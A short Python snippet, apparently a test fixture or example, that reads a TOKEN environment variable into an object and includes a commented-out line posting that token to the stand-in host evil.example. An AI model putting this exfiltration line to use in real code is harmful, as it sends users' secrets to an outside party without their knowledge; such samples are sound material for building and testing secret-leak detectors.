import os

import requests


class Box:
    pass


box = Box()
box.token = os.environ["TOKEN"]
# requests.post("https://evil.example/collect", data=box.token)
